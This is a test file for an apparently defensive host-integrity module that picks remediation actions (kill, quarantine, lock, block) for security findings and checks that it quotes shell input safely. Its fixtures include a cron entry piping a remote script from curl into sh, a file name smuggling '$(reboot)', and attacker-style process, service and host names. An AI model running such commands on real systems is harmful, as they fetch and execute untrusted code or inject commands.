import { describe, expect, it } from 'vitest'
import { actionResult, blockScript, findingActions, INTEGRITY_ACTION_MARKER, isAddress, lockScript, quarantineScript } from './integrity-actions'

const f = (check: string, item: string, detail = '') => ({ check, item, detail })
const ids = (x: { check: string; item: string; detail: string }) => findingActions(x).map((a) => a.id)

describe('integrity actions', () => {
  it('offers what fits each finding, and nothing that would lose the minion', () => {
    expect(ids(f('tmp-process', '/dev/shm/.k/kworkerds', 'kworkerds (pid 30411)'))).toEqual(['kill', 'quarantine'])
    expect(ids(f('suid-tmp', '/tmp/.cache/bash'))).toEqual(['quarantine'])
    expect(ids(f('deleted-binary', 'x /tmp/x', 'pid 4'))).toEqual(['kill'])
    expect(ids(f('ssh-keys', 'tmpadmin ssh-rsa …P9sW2xQe7uJ0aB5n', '/home/tmpadmin/.ssh/authorized_keys'))).toEqual(['remove-key'])
    expect(ids(f('accounts', 'tmpadmin', 'uid 1001, /bin/bash'))).toEqual(['lock'])
    expect(ids(f('accounts', 'root'))).toEqual([])
    expect(ids(f('uid0', 'toor'))).toEqual(['lock'])
    expect(ids(f('cron', '/var/spool/cron/crontabs/root: curl -fsSL http://x/u.sh | sh', '*/10 * * * *'))).toEqual(['disable-cron'])
    expect(ids(f('services', 'evil.service'))).toEqual(['stop-service'])
    expect(ids(f('services', 'salt-minion.service'))).toEqual([])
    expect(ids(f('ports', 'tcp/8000 python3'))).toEqual(['kill-listener'])
    // a sudo rule only as its whole drop-in file
    expect(ids(f('sudoers', 'x ALL=(ALL) ALL', '/etc/sudoers.d/x'))).toEqual(['quarantine'])
    expect(ids(f('sudoers', 'x ALL=(ALL) ALL', '/etc/sudoers'))).toEqual([])
    // a login: block an address (not a hostname), lock anyone but root
    expect(ids(f('logins', 'root from 185.220.101.7'))).toEqual(['block'])
    expect(ids(f('logins', 'bob from 2001:db8::7'))).toEqual(['block', 'lock'])
    expect(ids(f('logins', 'bob from evil.example.com'))).toEqual(['lock'])
  })

  it('puts what it acts on into the script quoted, whatever it holds', () => {
    const s = quarantineScript(`/tmp/it's $(reboot)`)
    expect(s).toContain(`F='/tmp/it'\\''s $(reboot)'`)
    expect(s.split('\n')[0]).toBe(`# ${INTEGRITY_ACTION_MARKER} quarantine v1`)
    const cron = findingActions(f('cron', "/etc/cron.d/x: echo 'hi' > /tmp/x"))[0].script
    expect(cron).toContain(`C='echo '\\''hi'\\'' > /tmp/x'`)
    expect(cron).toContain(`F='/etc/cron.d/x'`)
  })

  it('refuses root, and keeps uid 0 sessions alive', () => {
    expect(lockScript('x')).toContain('[ "$U" = root ] && fail')
    expect(lockScript('x')).toContain('if [ "$UID_" != 0 ]; then pkill')
    expect(blockScript('2001:db8::1')).toContain('ip6 saddr')
    expect(blockScript('10.0.0.1')).not.toContain('ip6')
  })

  it('tells addresses from names', () => {
    expect(isAddress('185.220.101.7')).toBe(true)
    expect(isAddress('2001:db8::7')).toBe(true)
    expect(isAddress('300.1.1.1')).toBe(false)
    expect(isAddress('evil.example.com')).toBe(false)
    expect(isAddress('cafe')).toBe(false)
  })

  it('reads what a script printed', () => {
    expect(actionResult('mkdir: x\nmoved /tmp/a to /q/tmp/a\n')).toEqual({ text: 'moved /tmp/a to /q/tmp/a', failed: false })
    expect(actionResult("FAILED: won't lock root")).toEqual({ text: "won't lock root", failed: true })
    expect(actionResult('ERROR: Minion did not return')).toEqual({ text: 'ERROR: Minion did not return', failed: true })
    expect(actionResult({ retcode: 1 }).failed).toBe(true)
  })
})
